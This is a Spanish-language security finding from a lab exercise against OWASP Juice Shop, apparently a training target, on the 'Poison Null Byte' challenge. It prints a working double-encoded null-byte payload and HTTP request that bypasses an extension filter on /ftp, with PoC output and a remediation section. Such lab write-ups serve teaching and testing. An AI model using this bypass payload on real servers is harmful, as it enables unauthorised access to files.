---
type: finding
target: juice-shop
slug: 08-null-byte
class: path-traversal
owasp: A01:2021 Broken Access Control
challenge: Poison Null Byte
severity: Medium
status: valid
created: 2026-12-22
---

# Descarga de archivos bloqueados mediante null byte

## Resumen
El servidor comprueba que el nombre acabe en `.md` o `.pdf` y **después** lo corta en `%00`. Lo que valida no es lo que sirve.

## Ubicación
- **Endpoint:** `GET /ftp/:file`
- **Parámetro / campo:** file
- **Precondición:** ninguna

## Pasos de reproducción
Con Juice Shop v20.5.0 en `http://localhost:3000`:
```bash
bash Projects/juice-shop/findings/poc/08-null-byte.sh
```

Petición clave:
```http
GET /ftp/package.json.bak%2500.md HTTP/1.1
Host: localhost:3000
```

**Payload:**
```text
package.json.bak%2500.md
```

## Evidencia
Salida real de la PoC (`evidencia/08-null-byte.txt`):
```text
CONTROL /ftp/package.json.bak          -> 403
ATAQUE  /ftp/package.json.bak%2500.md  -> 200
CONTENIDO {"name":"juice-shop","version":"6.2.0-SNAPSHOT"}
RETO Poison Null Byte: RESUELTO
RETO Forgotten Developer Backup: RESUELTO
```
- **Caido:** petición 437, registrada en la pestaña Findings.
- Al reproducirlo con `PROXY`, filtra tus peticiones con `req.raw.cont:"wapt-08"`.

## Impacto
Descarga de un archivo que el servidor pretendía bloquear. Contiene dependencias de una versión antigua (6.2.0), no de la desplegada. La técnica no permite salir de `/ftp`. También resuelve "Forgotten Developer Backup".

## Qué no funciona
- `package.json.bak` devuelve 403 (control).
- Se usa `%2500` y no `%00`: el servidor decodifica una vez y queda `%00`, que es lo que corta.

## Por qué funciona
Regla general: valida siempre el **mismo** valor que vas a usar. Cualquier transformación entre medias abre un hueco.

## Remediación
Normalizar primero y validar después. No publicar copias de seguridad ni listados de directorio.

## Validación
VERDICT: VALID
SEVERITY: Medium
CONFIDENCE: high
REASONING: Reproducido por el revisor con peticiones propias y control negativo.
